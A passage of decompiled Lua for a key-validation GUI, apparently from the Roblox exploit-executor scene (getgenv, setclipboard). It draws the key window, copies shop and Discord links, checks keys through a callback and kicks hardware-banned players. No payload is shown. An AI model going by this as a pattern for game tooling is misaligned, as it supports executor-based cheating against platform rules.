    v407.ScaleType = Enum.ScaleType.Fit
    v407.Parent = v406
    v406.MouseEnter:Connect(function()
        v4:Create(v407, TweenInfo.new(0.15), {ImageColor3 = v12.Theme.Accent}):Play()
    end)
    v406.MouseLeave:Connect(function()
        v4:Create(v407, TweenInfo.new(0.15), {ImageColor3 = v12.Theme.TextDim}):Play()
    end)
    local v408 = Instance.new("TextButton")
    v408.Size = UDim2.new(0, 36, 0, 36)
    v408.Position = UDim2.new(0.5, 0, 0, 213)
    v408.AnchorPoint = Vector2.new(0.5, 0)
    v408.BackgroundColor3 = v12.Theme.Background
    v408.BorderSizePixel = 0
    v408.Text = ""
    v408.AutoButtonColor = false
    v408.Parent = v386
    Instance.new("UICorner", v408).CornerRadius = UDim.new(0, 4)
    local v409 = Instance.new("ImageLabel")
    v409.Size = UDim2.new(0, 18, 0, 18)
    v409.Position = UDim2.new(0.5, 0, 0.5, 0)
    v409.AnchorPoint = Vector2.new(0.5, 0.5)
    v409.BackgroundTransparency = 1
    v409.Image = v49("discord")
    v409.ImageColor3 = v12.Theme.Discord
    v409.ScaleType = Enum.ScaleType.Fit
    v409.Parent = v408
    v408.MouseEnter:Connect(function()
        v4:Create(v409, TweenInfo.new(0.15), {ImageColor3 = v12.Theme.DiscordHover}):Play()
    end)
    v408.MouseLeave:Connect(function()
        v4:Create(v409, TweenInfo.new(0.15), {ImageColor3 = v12.Theme.Discord}):Play()
    end)
    local v410 = Instance.new("TextButton")
    v410.Size = UDim2.new(0, 36, 0, 36)
    v410.Position = UDim2.new(0.5, 44, 0, 213)
    v410.AnchorPoint = Vector2.new(0.5, 0)
    v410.BackgroundColor3 = v12.Theme.Background
    v410.BorderSizePixel = 0
    v410.Text = ""
    v410.AutoButtonColor = false
    v410.Parent = v386
    Instance.new("UICorner", v410).CornerRadius = UDim.new(0, 4)
    local v411 = Instance.new("ImageLabel")
    v411.Size = UDim2.new(0, 18, 0, 18)
    v411.Position = UDim2.new(0.5, 0, 0.5, 0)
    v411.AnchorPoint = Vector2.new(0.5, 0.5)
    v411.BackgroundTransparency = 1
    v411.Image = v49("changelog")
    v411.ImageColor3 = v12.Theme.TextDim
    v411.ScaleType = Enum.ScaleType.Fit
    v411.Parent = v410
    v410.MouseEnter:Connect(function()
        v4:Create(v411, TweenInfo.new(0.15), {ImageColor3 = v12.Theme.Text}):Play()
    end)
    v410.MouseLeave:Connect(function()
        v4:Create(v411, TweenInfo.new(0.15), {ImageColor3 = v12.Theme.TextDim}):Play()
    end)

    if # v12.Changelog == 0 then
        v410.Visible = false
        v406.Position = UDim2.new(0.5, -22, 0, 213)
        v408.Position = UDim2.new(0.5, 22, 0, 213)
    end

    local v412 = v109(v386, 300, 265)
    v406.MouseButton1Click:Connect(function()
        v384.toggleUser(v407)
    end)
    v410.MouseButton1Click:Connect(function()
        v384.toggleCL(v411)
    end)

    local function v413(v414)
        v384.closeAllPanels(v407, v411, function()
            v412.close(function()
                task.wait(0.3)
                v414()
            end)
        end)
    end

    v393.MouseButton1Click:Connect(function()
        v12:Notify("Goodbye", "See you next time!", 2, "close")
        v413(function()
            v86()
            v4:Create(v385, TweenInfo.new(0.4, Enum.EasingStyle.Quart), {Position = UDim2.new(0.5, 0, -0.5, 0)}):Play()
            v4:Create(v386, TweenInfo.new(0.3), {BackgroundTransparency = 1}):Play()
            v4:Create(v387, TweenInfo.new(0.3), {Transparency = 1}):Play()
            task.wait(0.4)
            v383:Destroy()
        end)

        if v12.Callbacks.OnClose then
            v12.Callbacks.OnClose()
        end
    end)
    v400.MouseButton1Click:Connect(function()
        v12:Notify("Launching", "Script loaded successfully!", 2, "success")
        getgenv().SCRIPT_KEY = "KEYLESS"
        getgenv().ArqelLoaded = false
        v413(function()
            v84()
            v4:Create(v385, TweenInfo.new(0.4, Enum.EasingStyle.Quart), {Position = UDim2.new(0.5, 0, -0.5, 0)}):Play()
            v4:Create(v386, TweenInfo.new(0.3), {BackgroundTransparency = 1}):Play()
            v4:Create(v387, TweenInfo.new(0.3), {Transparency = 1}):Play()
            task.wait(0.4)
            v383:Destroy()

            if not (v13.IsJunkieMode or not v12.Callbacks.OnSuccess) then
                v12.Callbacks.OnSuccess()
            end
        end)
    end)
    v408.MouseButton1Click:Connect(function()
        if v12.Links.Discord ~= "" then
            v12:Notify("Discord", "Invite link copied!", 2, "discord")
            pcall(function()
                setclipboard(v12.Links.Discord)
            end)
        end
    end)
    v90(v388, v385)
    v4:Create(v385, TweenInfo.new(0.5, Enum.EasingStyle.Quart), {Position = UDim2.new(0.5, 0, 0.45, 0)}):Play()
    task.wait(0.6)
    v412.open(function()
        v396.Size = UDim2.new(0, 0, 0, 0)
        v4:Create(v396, TweenInfo.new(0.4, Enum.EasingStyle.Back, Enum.EasingDirection.Out), {Size = UDim2.new(0, 24, 0, 24)}):Play()
        task.wait(0.2)
        v384.toggleUser(v407)

        if 0 < # v12.Changelog then
            task.wait(0.3)
            v384.toggleCL(v411)
        end
    end)
end

local function v415()
    local v416 = v11:FindFirstChild("ArqelKeySystem")

    if v416 then
        v416:Destroy()
    end

    local v417 = v11:FindFirstChild("ArqelKeylessSystem")

    if v417 then
        v417:Destroy()
    end

    v82()
    local v418 = v17()
    local v419 = v18()
    local v420 = v54()
    local v421 = v420 and 53 or 0
    local v422 = v418 and math.clamp(360 * v419, 320, 400) or 360
    local v423 = v418 and math.clamp(400 * v419, 320, 440) or 400
    local v424 = v422 + v421
    local v425 = v418 and math.clamp(56 * v419, 48, 62) or 56
    local v426 = v418 and math.clamp(42 * v419, 38, 48) or 42
    local v427 = v418 and math.clamp(60 * v419, 52, 68) or 60
    local v428 = Instance.new("ScreenGui")
    v428.Name = "ArqelKeySystem"
    v428.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
    v428.ResetOnSpawn = false
    v428.IgnoreGuiInset = true
    v428.Parent = v11
    local v429 = v344(v423, v424, v422, 180, 220, 12, {gui = v428})
    local v430 = v429.container
    local v431 = v429.mainFrame
    local v432 = Instance.new("Frame")
    v432.Size = UDim2.new(1, 0, 0, 50)
    v432.BackgroundColor3 = v12.Theme.Header
    v432.BorderSizePixel = 0
    v432.Active = true
    v432.Parent = v431
    Instance.new("UICorner", v432).CornerRadius = UDim.new(0, 4)
    local v433 = Instance.new("Frame")
    v433.Size = UDim2.new(1, 0, 0, 6)
    v433.Position = UDim2.new(0, 0, 1, -6)
    v433.BackgroundColor3 = v12.Theme.Header
    v433.BorderSizePixel = 0
    v433.Parent = v432
    local v434 = Instance.new("Frame")
    v434.Size = UDim2.new(1, 0, 0, 1)
    v434.Position = UDim2.new(0, 0, 1, 0)
    v434.BackgroundColor3 = v12.Theme.Accent
    v434.BackgroundTransparency = 0.6
    v434.BorderSizePixel = 0
    v434.Parent = v432
    local v435 = Instance.new("ImageLabel")
    v435.Size = v12.Appearance.IconSize
    v435.Position = UDim2.new(0, 14, 0.5, 0)
    v435.AnchorPoint = Vector2.new(0, 0.5)
    v435.BackgroundTransparency = 1
    v435.Image = v51()
    v435.ImageColor3 = v12.Theme.Text
    v435.ScaleType = Enum.ScaleType.Fit
    v435.Parent = v432
    local v436 = Instance.new("TextLabel")
    v436.Size = UDim2.new(1, -90, 1, 0)
    v436.Position = UDim2.new(0, 14 + v12.Appearance.IconSize.X.Offset + 10, 0, 0)
    v436.BackgroundTransparency = 1
    v436.Text = v12.Appearance.Title
    v436.TextColor3 = v12.Theme.Text
    v436.TextSize = v418 and 24 or 26
    v436.Font = Enum.Font.ArimoBold
    v436.TextXAlignment = Enum.TextXAlignment.Left
    v436.Parent = v432
    local v437 = Instance.new("ImageButton")
    v437.Size = UDim2.new(0, 22, 0, 22)
    v437.Position = UDim2.new(1, -14, 0.5, 0)
    v437.AnchorPoint = Vector2.new(1, 0.5)
    v437.BackgroundTransparency = 1
    v437.Image = v49("close")
    v437.ImageColor3 = v12.Theme.TextDim
    v437.ScaleType = Enum.ScaleType.Fit
    v437.Parent = v432
    v437.MouseEnter:Connect(function()
        v4:Create(v437, TweenInfo.new(0.15), {ImageColor3 = v12.Theme.Error}):Play()
    end)
    v437.MouseLeave:Connect(function()
        v4:Create(v437, TweenInfo.new(0.15), {ImageColor3 = v12.Theme.TextDim}):Play()
    end)
    local v438 = Instance.new("Frame")
    v438.Size = UDim2.new(0.94, 0, 0, v427)
    v438.Position = UDim2.new(0.5, 0, 0, 60)
    v438.AnchorPoint = Vector2.new(0.5, 0)
    v438.BackgroundColor3 = v12.Theme.Input
    v438.BorderSizePixel = 0
    v438.ClipsDescendants = true
    v438.Parent = v431
    Instance.new("UICorner", v438).CornerRadius = UDim.new(0, 4)
    local v439 = Instance.new("UIStroke", v438)
    v439.Color = v12.Theme.Accent
    v439.Thickness = 1
    v439.Transparency = 0.8
    local v440 = Instance.new("ImageLabel")
    v440.Size = UDim2.new(0, 24, 0, 24)
    v440.Position = UDim2.new(0, 16, 0.5, 0)
    v440.AnchorPoint = Vector2.new(0, 0.5)
    v440.BackgroundTransparency = 1
    v440.Image = v49("lock")
    v440.ImageColor3 = v12.Theme.StatusIdle
    v440.ScaleType = Enum.ScaleType.Fit
    v440.Parent = v438
    local v441 = Instance.new("TextLabel")
    v441.Size = UDim2.new(1, -60, 1, 0)
    v441.Position = UDim2.new(0, 52, 0, 0)
    v441.BackgroundTransparency = 1
    v441.Text = v12.Appearance.Subtitle
    v441.TextColor3 = v12.Theme.StatusIdle
    v441.TextSize = v418 and 17 or 18
    v441.Font = Enum.Font.ArimoBold
    v441.TextXAlignment = Enum.TextXAlignment.Left
    v441.TextTruncate = Enum.TextTruncate.AtEnd
    v441.Parent = v438
    local v442 = 60 + v427 + 10
    local v443 = Instance.new("Frame")
    v443.Size = UDim2.new(0.94, 0, 0, v425)
    v443.Position = UDim2.new(0.5, 0, 0, v442)
    v443.AnchorPoint = Vector2.new(0.5, 0)
    v443.BackgroundColor3 = v12.Theme.Input
    v443.BorderSizePixel = 0
    v443.ClipsDescendants = true
    v443.Parent = v431
    Instance.new("UICorner", v443).CornerRadius = UDim.new(0, 4)
    local v444 = Instance.new("UIStroke", v443)
    v444.Color = v12.Theme.Accent
    v444.Thickness = 1
    v444.Transparency = 0.7
    local v445 = Instance.new("TextBox")
    v445.Size = UDim2.new(1, -24, 1, 0)
    v445.Position = UDim2.new(0, 12, 0.5, 0)
    v445.AnchorPoint = Vector2.new(0, 0.5)
    v445.BackgroundTransparency = 1
    v445.Text = ""
    v445.TextColor3 = v12.Theme.Text
    v445.PlaceholderText = "Enter your key..."
    v445.PlaceholderColor3 = v12.Theme.TextDim
    v445.TextSize = v418 and 17 or 18
    v445.Font = Enum.Font.ArimoBold
    v445.ClearTextOnFocus = false
    v445.TextTruncate = Enum.TextTruncate.AtEnd
    v445.TextXAlignment = Enum.TextXAlignment.Left
    v445.Parent = v443
    v445.Focused:Connect(function()
        v4:Create(v444, TweenInfo.new(0.15), {Transparency = 0.3}):Play()
    end)
    v445.FocusLost:Connect(function()
        v4:Create(v444, TweenInfo.new(0.15), {Transparency = 0.7}):Play()
    end)
    local v446 = v442 + v425 + 12
    local v447 = Instance.new("Frame")
    v447.Size = UDim2.new(1, 0, 0, 3)
    v447.Position = UDim2.new(0, 0, 0, v446)
    v447.BackgroundColor3 = v12.Theme.Divider
    v447.BorderSizePixel = 0
    v447.Parent = v431
    local v448 = v446 + 15

    local function v449(v450, v451, v452, v453)
        local v454 = Instance.new("TextButton")
        v454.Size = UDim2.new(0.75, 0, 0, v426)
        v454.Position = UDim2.new(0.5, 0, 0, v453)
        v454.AnchorPoint = Vector2.new(0.5, 0)
        v454.BackgroundColor3 = v452 and v12.Theme.Accent or v12.Theme.Input
        v454.BorderSizePixel = 0
        v454.Text = ""
        v454.AutoButtonColor = false
        v454.Parent = v431
        Instance.new("UICorner", v454).CornerRadius = UDim.new(0, 4)
        local v455 = Instance.new("UIStroke", v454)
        v455.Color = v452 and v12.Theme.AccentHover or v12.Theme.Accent
        v455.Thickness = 1
        v455.Transparency = v452 and 0.5 or 0.7
        local v456 = Instance.new("Frame")
        v456.Size = UDim2.new(1, 0, 1, 0)
        v456.BackgroundTransparency = 1
        v456.Parent = v454
        local v457 = Instance.new("UIListLayout", v456)
        v457.FillDirection = Enum.FillDirection.Horizontal
        v457.HorizontalAlignment = Enum.HorizontalAlignment.Center
        v457.VerticalAlignment = Enum.VerticalAlignment.Center
        v457.Padding = UDim.new(0, 8)
        local v458 = Instance.new("ImageLabel")
        v458.Size = UDim2.new(0, 18, 0, 18)
        v458.BackgroundTransparency = 1
        v458.Image = v49(v451)
        v458.ImageColor3 = v12.Theme.Text
        v458.ScaleType = Enum.ScaleType.Fit
        v458.LayoutOrder = 1
        v458.Parent = v456
        local v459 = Instance.new("TextLabel")
        v459.Size = UDim2.new(0, 0, 0, 20)
        v459.AutomaticSize = Enum.AutomaticSize.X
        v459.BackgroundTransparency = 1
        v459.Text = v450
        v459.TextColor3 = v12.Theme.Text
        v459.TextSize = 14
        v459.Font = Enum.Font.ArimoBold
        v459.LayoutOrder = 2
        v459.Parent = v456
        local v460 = v454.BackgroundColor3
        local v461 = v452 and v12.Theme.AccentHover or v12.Theme.Accent
        v454.MouseEnter:Connect(function()
            v4:Create(v454, TweenInfo.new(0.15), {BackgroundColor3 = v461}):Play()
        end)
        v454.MouseLeave:Connect(function()
            v4:Create(v454, TweenInfo.new(0.15), {BackgroundColor3 = v460}):Play()
        end)
        return v454
    end

    local v462 = v449("Get Key", "key", false, v448)
    local v463 = v449("Redeem Key", "shield", true, v448 + v426 + 5)
    local v464 = v448 + v426 * 2 + 10
    local v465 = Instance.new("TextButton")
    v465.Size = UDim2.new(0, 36, 0, 36)
    v465.Position = UDim2.new(0.5, -44, 0, v464)
    v465.AnchorPoint = Vector2.new(0.5, 0)
    v465.BackgroundColor3 = v12.Theme.Background
    v465.BorderSizePixel = 0
    v465.Text = ""
    v465.AutoButtonColor = false
    v465.Parent = v431
    Instance.new("UICorner", v465).CornerRadius = UDim.new(0, 4)
    local v466 = Instance.new("ImageLabel")
    v466.Size = UDim2.new(0, 18, 0, 18)
    v466.Position = UDim2.new(0.5, 0, 0.5, 0)
    v466.AnchorPoint = Vector2.new(0.5, 0.5)
    v466.BackgroundTransparency = 1
    v466.Image = v49("user")
    v466.ImageColor3 = v12.Theme.TextDim
    v466.ScaleType = Enum.ScaleType.Fit
    v466.Parent = v465
    v465.MouseEnter:Connect(function()
        v4:Create(v466, TweenInfo.new(0.15), {ImageColor3 = v12.Theme.Accent}):Play()
    end)
    v465.MouseLeave:Connect(function()
        v4:Create(v466, TweenInfo.new(0.15), {ImageColor3 = v12.Theme.TextDim}):Play()
    end)
    local v467 = Instance.new("TextButton")
    v467.Size = UDim2.new(0, 36, 0, 36)
    v467.Position = UDim2.new(0.5, 0, 0, v464)
    v467.AnchorPoint = Vector2.new(0.5, 0)
    v467.BackgroundColor3 = v12.Theme.Background
    v467.BorderSizePixel = 0
    v467.Text = ""
    v467.AutoButtonColor = false
    v467.Parent = v431
    Instance.new("UICorner", v467).CornerRadius = UDim.new(0, 4)
    local v468 = Instance.new("ImageLabel")
    v468.Size = UDim2.new(0, 18, 0, 18)
    v468.Position = UDim2.new(0.5, 0, 0.5, 0)
    v468.AnchorPoint = Vector2.new(0.5, 0.5)
    v468.BackgroundTransparency = 1
    v468.Image = v49("discord")
    v468.ImageColor3 = v12.Theme.Discord
    v468.ScaleType = Enum.ScaleType.Fit
    v468.Parent = v467
    v467.MouseEnter:Connect(function()
        v4:Create(v468, TweenInfo.new(0.15), {ImageColor3 = v12.Theme.DiscordHover}):Play()
    end)
    v467.MouseLeave:Connect(function()
        v4:Create(v468, TweenInfo.new(0.15), {ImageColor3 = v12.Theme.Discord}):Play()
    end)
    local v469 = Instance.new("TextButton")
    v469.Size = UDim2.new(0, 36, 0, 36)
    v469.Position = UDim2.new(0.5, 44, 0, v464)
    v469.AnchorPoint = Vector2.new(0.5, 0)
    v469.BackgroundColor3 = v12.Theme.Background
    v469.BorderSizePixel = 0
    v469.Text = ""
    v469.AutoButtonColor = false
    v469.Parent = v431
    Instance.new("UICorner", v469).CornerRadius = UDim.new(0, 4)
    local v470 = Instance.new("ImageLabel")
    v470.Size = UDim2.new(0, 18, 0, 18)
    v470.Position = UDim2.new(0.5, 0, 0.5, 0)
    v470.AnchorPoint = Vector2.new(0.5, 0.5)
    v470.BackgroundTransparency = 1
    v470.Image = v49("changelog")
    v470.ImageColor3 = v12.Theme.TextDim
    v470.ScaleType = Enum.ScaleType.Fit
    v470.Parent = v469
    v469.MouseEnter:Connect(function()
        v4:Create(v470, TweenInfo.new(0.15), {ImageColor3 = v12.Theme.Text}):Play()
    end)
    v469.MouseLeave:Connect(function()
        v4:Create(v470, TweenInfo.new(0.15), {ImageColor3 = v12.Theme.TextDim}):Play()
    end)

    if # v12.Changelog == 0 then
        v469.Visible = false
        v465.Position = UDim2.new(0.5, -22, 0, v464)
        v467.Position = UDim2.new(0.5, 22, 0, v464)
    end

    local v471

    if v420 then
        local v472 = Instance.new("Frame")
        v472.Size = UDim2.new(1, 0, 0, 1)
        v472.Position = UDim2.new(0, 0, 1, -53)
        v472.AnchorPoint = Vector2.new(0, 0)
        v472.BackgroundColor3 = v12.Theme.Accent
        v472.BackgroundTransparency = 0.6
        v472.BorderSizePixel = 0
        v472.Parent = v431
        local v473 = Instance.new("Frame")
        v473.Size = UDim2.new(1, 0, 0, 52)
        v473.Position = UDim2.new(0, 0, 1, -52)
        v473.AnchorPoint = Vector2.new(0, 0)
        v473.BackgroundColor3 = v12.Theme.Header
        v473.BorderSizePixel = 0
        v473.ClipsDescendants = true
        v473.Parent = v431
        Instance.new("UICorner", v473).CornerRadius = UDim.new(0, 4)
        local v474 = Instance.new("Frame")
        v474.Size = UDim2.new(1, 0, 0, 8)
        v474.Position = UDim2.new(0, 0, 0, 0)
        v474.BackgroundColor3 = v12.Theme.Header
        v474.BorderSizePixel = 0
        v474.Parent = v473
        local v475 = Instance.new("Frame")
        v475.Size = UDim2.new(0, 32, 0, 32)
        v475.Position = UDim2.new(0, 14, 0.5, 0)
        v475.AnchorPoint = Vector2.new(0, 0.5)
        v475.BackgroundColor3 = v12.Theme.Accent
        v475.BackgroundTransparency = 0.7
        v475.BorderSizePixel = 0
        v475.Parent = v473
        Instance.new("UICorner", v475).CornerRadius = UDim.new(0, 4)
        local v476 = Instance.new("UIStroke", v475)
        v476.Color = v12.Theme.Accent
        v476.Thickness = 1
        v476.Transparency = 0.5
        local v477 = Instance.new("ImageLabel")
        v477.Size = UDim2.new(0, 28, 0, 28)
        v477.Position = UDim2.new(0.5, 0, 0.5, 0)
        v477.AnchorPoint = Vector2.new(0.5, 0.5)
        v477.BackgroundTransparency = 1
        v477.Image = v53()
        v477.ImageColor3 = v12.Theme.Text
        v477.ScaleType = Enum.ScaleType.Fit
        v477.Parent = v475
        local v478 = v423 - 56 - 60 - 14 - 8
        local v479 = Instance.new("TextLabel")
        v479.Size = UDim2.new(0, v478, 0, 18)
        v479.Position = UDim2.new(0, 56, 0, 9)
        v479.BackgroundTransparency = 1
        v479.Text = v12.Shop.Title
        v479.TextColor3 = v12.Theme.Text
        v479.TextSize = v418 and 13 or 14
        v479.Font = Enum.Font.ArimoBold
        v479.TextXAlignment = Enum.TextXAlignment.Left
        v479.TextTruncate = Enum.TextTruncate.AtEnd
        v479.Parent = v473
        local v480 = Instance.new("TextLabel")
        v480.Size = UDim2.new(0, v478, 0, 14)
        v480.Position = UDim2.new(0, 56, 0, 29)
        v480.BackgroundTransparency = 1
        v480.Text = v12.Shop.Subtitle
        v480.TextColor3 = v12.Theme.TextDim
        v480.TextSize = v418 and 10 or 11
        v480.Font = Enum.Font.ArimoBold
        v480.TextXAlignment = Enum.TextXAlignment.Left
        v480.TextTruncate = Enum.TextTruncate.AtEnd
        v480.Parent = v473
        v471 = Instance.new("TextButton")
        v471.Size = UDim2.new(0, 60, 0, 30)
        v471.Position = UDim2.new(1, -14, 0.5, 0)
        v471.AnchorPoint = Vector2.new(1, 0.5)
        v471.BackgroundColor3 = v12.Theme.Accent
        v471.BorderSizePixel = 0
        v471.Text = ""
        v471.AutoButtonColor = false
        v471.Parent = v473
        Instance.new("UICorner", v471).CornerRadius = UDim.new(0, 4)
        local v481 = Instance.new("UIStroke", v471)
        v481.Color = v12.Theme.AccentHover
        v481.Thickness = 1
        v481.Transparency = 0.5
        local v482 = Instance.new("Frame")
        v482.Size = UDim2.new(1, 0, 1, 0)
        v482.BackgroundTransparency = 1
        v482.Parent = v471
        local v483 = Instance.new("UIListLayout", v482)
        v483.FillDirection = Enum.FillDirection.Horizontal
        v483.HorizontalAlignment = Enum.HorizontalAlignment.Center
        v483.VerticalAlignment = Enum.VerticalAlignment.Center
        v483.Padding = UDim.new(0, 5)
        local v484 = Instance.new("ImageLabel")
        v484.Size = UDim2.new(0, 14, 0, 14)
        v484.BackgroundTransparency = 1
        v484.Image = v49("cart")
        v484.ImageColor3 = v12.Theme.Text
        v484.ScaleType = Enum.ScaleType.Fit
        v484.LayoutOrder = 1
        v484.Parent = v482
        local v485 = Instance.new("TextLabel")
        v485.Size = UDim2.new(0, 0, 0, 14)
        v485.AutomaticSize = Enum.AutomaticSize.X
        v485.BackgroundTransparency = 1
        v485.Text = v12.Shop.ButtonText
        v485.TextColor3 = v12.Theme.Text
        v485.TextSize = v418 and 11 or 12
        v485.Font = Enum.Font.ArimoBold
        v485.LayoutOrder = 2
        v485.Parent = v482
        v471.MouseEnter:Connect(function()
            v4:Create(v471, TweenInfo.new(0.15), {BackgroundColor3 = v12.Theme.AccentHover}):Play()
        end)
        v471.MouseLeave:Connect(function()
            v4:Create(v471, TweenInfo.new(0.15), {BackgroundColor3 = v12.Theme.Accent}):Play()
        end)
        v471.MouseButton1Click:Connect(function()
            if v12.Shop.Link ~= "" then
                pcall(function()
                    setclipboard(v12.Shop.Link)
                end)
                v12:Notify("Shop", "Shop link copied to clipboard!", 2, "copy")
            end
        end)
    end

    local v486 = v109(v431, v423, v424)
    v465.MouseButton1Click:Connect(function()
        v429.toggleUser(v466)
    end)
    v469.MouseButton1Click:Connect(function()
        v429.toggleCL(v470)
    end)
    local v487
    local v488

    local function v489(v490, v491)
        if v487 then
            v487:Disconnect()
            v487 = nil
            v440.Rotation = 0
        end

        if v488 then
            task.cancel(v488)
            v488 = nil
        end

        local v492 = v12.Theme.StatusIdle
        local v493 = v49("lock")
        local v494 = v491 or "No key detected"
        local v495

        repeat
            if v490 ~= "verifying" then
                if not (v490 ~= "success") then
                    v492 = v12.Theme.Success
                    v493 = v49("check")

                    if v491 then
                        v494 = v491
                        break
                    end

                    v494 = "Access Granted"
                    break
                end

                if v490 == "error" then
                    v492 = v12.Theme.Error
                    v493 = v49("alert")

                    if v491 then
                        v494 = v491
                        break
                    end

                    v494 = "Invalid Key"
                end
            else
                v492 = v12.Theme.Accent
                v493 = v49("loading")
                v494 = "Verifying key"
                v487 = v8.Heartbeat:Connect(function(v496)
                    if not v440.Parent then
                        if v487 then
                            v487:Disconnect()
                        end
                    else
                        v440.Rotation = (v440.Rotation + v496 * 360) % 360
                    end
                end)
                v495 = {".", "..", "...", ""}
                local v497 = 1
                v488 = task.spawn(function()
                    while not (not v441.Parent or not v441.Text.find(v441.Text, "Verifying", 1, true)) do
                        v441.Text = v494 .. v495[v497]
                        v497 = v497 % # v495 + 1
                        task.wait(0.4)
                    end
                end)
            end
        until true

        v4:Create(v441, TweenInfo.new(0.3), {TextColor3 = v492}):Play()
        local v498 = v4:Create(v440, TweenInfo.new(0.3), {ImageColor3 = v492})
        v495 = v498.Play
        v495(v498)
        v441.Text = v494
        v440.Image = v493
    end

    local function v499(v500)
        v429.closeAllPanels(v466, v470, function()
            v486.close(function()
                task.wait(0.3)
                v500()
            end)
        end)
    end

    v437.MouseButton1Click:Connect(function()
        v12:Notify("Goodbye", "See you next time!", 2, "close")
        v499(function()
            v86()
            v4:Create(v430, TweenInfo.new(0.4, Enum.EasingStyle.Quart), {Position = UDim2.new(0.5, 0, -0.5, 0)}):Play()
            v4:Create(v431, TweenInfo.new(0.3), {BackgroundTransparency = 1}):Play()
            task.wait(0.4)
            v428:Destroy()

            if v12.Callbacks.OnClose then
                v12.Callbacks.OnClose()
            end
        end)
    end)

    local function v501()
        local v502 = v445.Text:gsub("%s+", "")
        local v503 = false
        local v504 = false
        local v505
        local v506

        repeat
            if v502 ~= "" then
                v489("verifying")
                v463.Active = false
                task.wait(0.3)
                v505 = "Invalid key"

                if not v13.ValidateFunction then
                    v503 = true
                    break
                end

                local v507, v508, v509 = pcall(v13.ValidateFunction, v502)

                if not v507 then
                    v503 = true
                    break
                end

                if type(v508) ~= "table" then
                    if type(v508) ~= "boolean" then
                        v503 = true
                        break
                    end

                    v506 = v508

                    if v509 then
                        v505 = v509
                        v504 = true
                        break
                    end

                    v505 = "Invalid key"
                    v504 = true
                    break
                end

                v506 = v508.valid == true
                local v510 = {KEY_INVALID = "Key not found in system", KEY_EXPIRED = "Key has expired", HWID_BANNED = "Hardware banned", KEY_INVALIDATED = "Key was revoked", ALREADY_USED = "One-time key already used", HWID_MISMATCH = "HWID limit reached", SERVICE_NOT_FOUND = "Service not found", SERVICE_MISMATCH = "Wrong service", PREMIUM_REQUIRED = "Premium required", ERROR = "Network error"}
                local v511 = v508.error or "Unknown"
                v505 = v510[v511] or v508.message or v511

                if not (v511 == "HWID_BANNED") then
                    v504 = true
                    break
                end

                task.delay(2, function()
                    v2(v10.LocalPlayer):Kick("Hardware banned")
                end)
                v504 = true
                break
            end

            v12:Notify("Error", "Please enter your key", 3, "warning")
        until true

        if v503 then
            v463.Active = true
            v489("error", v505)
            v12:Notify("Invalid", v505, 4, "error")

            if v12.Callbacks.OnFail then
                v12.Callbacks.OnFail(v505)
            end
        end

        if v504 then
            v463.Active = true

            if not v506 then
                v489("error", v505)
                v12:Notify("Invalid", v505, 4, "error")

                if v12.Callbacks.OnFail then
                    v12.Callbacks.OnFail(v505)
                end
            else
                v26(v502)
                getgenv().SCRIPT_KEY = v502
                getgenv().ArqelLoaded = false
                v489("success")
                v12:Notify("Success", "Key validated successfully!", 2, "success")
                task.wait(1)
                v499(function()
                    v84()
                    v4:Create(v430, TweenInfo.new(0.4, Enum.EasingStyle.Quart), {Position = UDim2.new(0.5, 0, -0.5, 0)}):Play()
                    v4:Create(v431, TweenInfo.new(0.3), {BackgroundTransparency = 1}):Play()
                    task.wait(0.4)
                    v428:Destroy()

                    if not (v13.IsJunkieMode or not v12.Callbacks.OnSuccess) then
                        v12.Callbacks.OnSuccess()
                    end
                end)
            end
        end
    end

    v463.MouseButton1Click:Connect(v501)
    v462.MouseButton1Click:Connect(function()
        if v12.Links.GetKey ~= "" then
            v12:Notify("Copied", "Key link copied!", 3, "copy")
            pcall(function()
                setclipboard(v12.Links.GetKey)
            end)
        else
            v12:Notify("Error", "No key link set", 3, "warning")
        end
    end)
    v467.MouseButton1Click:Connect(function()
        if v12.Links.Discord ~= "" then
            v12:Notify("Discord", "Invite link copied!", 2, "discord")
            pcall(function()
                setclipboard(v12.Links.Discord)
            end)
        end
    end)
    v445.FocusLost:Connect(function(v512)
        if v512 then
            v501()
        end
    end)
    v90(v432, v430)
    local v513 = v4.Create
    local v514 = TweenInfo.new(0.5, Enum.EasingStyle.Quart)
    local v515 = {}
    v471 = 0.45
    v515.Position = UDim2.new(0.5, 0, 0.45, 0)
    v513(v4, v430, v514, v515):Play()
    task.wait(0.6)
    v486.open(function()
        task.wait(0.2)
        v429.toggleUser(v466)

        if 0 < # v12.Changelog then
            task.wait(0.3)
            v429.toggleCL(v470)
        end
    end)
end

v12.Launch = function()
    v13.IsJunkieMode = false
    v13.ValidateFunction = v12.Callbacks.OnVerify
    local v516 = getgenv().SCRIPT_KEY

    repeat
        if not v516 or v516 == "" then
            getgenv().ArqelClosed = false
            v192(function()
                local v517 = v12.Options.Keyless

                repeat
                    if v517 ~= true then
                        if not (not v12.Storage.AutoLoad or not v13.ValidateFunction) then
                            local v518 = v28()

                            if not (not v518 or not (v518 ~= "")) then
                                v12:Notify("Checking", "Validating saved key...", 2, "shield")
                                task.wait(0.5)

                                if v102(v518, v13.ValidateFunction) then
                                    getgenv().SCRIPT_KEY = v518
                                    v12:Notify("Welcome Back", "Key validated!", 2, "success")

                                    if not v12.Callbacks.OnSuccess then
                                        return 
                                    end

                                    v12.Callbacks.OnSuccess()
                                    return 
                                end

                                v32()
                                v12:Notify("Expired", "Saved key is no longer valid", 3, "warning")
                                task.wait(1)
                            end
                        end

                        v415()
                        break
                    end

                    if not (v12.Options.KeylessUI ~= false) then
                        v343()
                        return 
                    end

                    v379()
                until true

                while not getgenv().SCRIPT_KEY do
                    task.wait(0.1)
                end
            end)
        else
            if v516 ~= "KEYLESS" and (not v13.ValidateFunction or not v102(v516, v13.ValidateFunction)) then
                getgenv().SCRIPT_KEY = nil
                getgenv().ArqelClosed = false
                v192(function()
                    local v519 = v12.Options.Keyless

                    repeat
                        if v519 ~= true then
                            if not (not v12.Storage.AutoLoad or not v13.ValidateFunction) then
                                local v520 = v28()

                                if not (not v520 or not (v520 ~= "")) then
                                    v12:Notify("Checking", "Validating saved key...", 2, "shield")
                                    task.wait(0.5)

                                    if v102(v520, v13.ValidateFunction) then
                                        getgenv().SCRIPT_KEY = v520
                                        v12:Notify("Welcome Back", "Key validated!", 2, "success")

                                        if not v12.Callbacks.OnSuccess then
                                            return 
                                        end

                                        v12.Callbacks.OnSuccess()
                                        return 
                                    end

                                    v32()
                                    v12:Notify("Expired", "Saved key is no longer valid", 3, "warning")
                                    task.wait(1)
                                end
                            end

                            v415()
                            break
                        end

